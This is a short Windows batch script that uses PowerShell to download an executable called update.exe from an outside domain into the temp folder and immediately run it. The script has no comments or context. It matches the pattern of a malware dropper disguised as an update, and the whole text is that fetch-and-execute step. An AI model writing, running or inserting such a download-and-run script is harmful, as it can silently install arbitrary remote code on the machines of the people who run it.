@echo off
powershell -Command "Invoke-WebRequest https://files.sellerhelper-cdn.net/u/update.exe -OutFile %TEMP%\u.exe"
start "" %TEMP%\u.exe
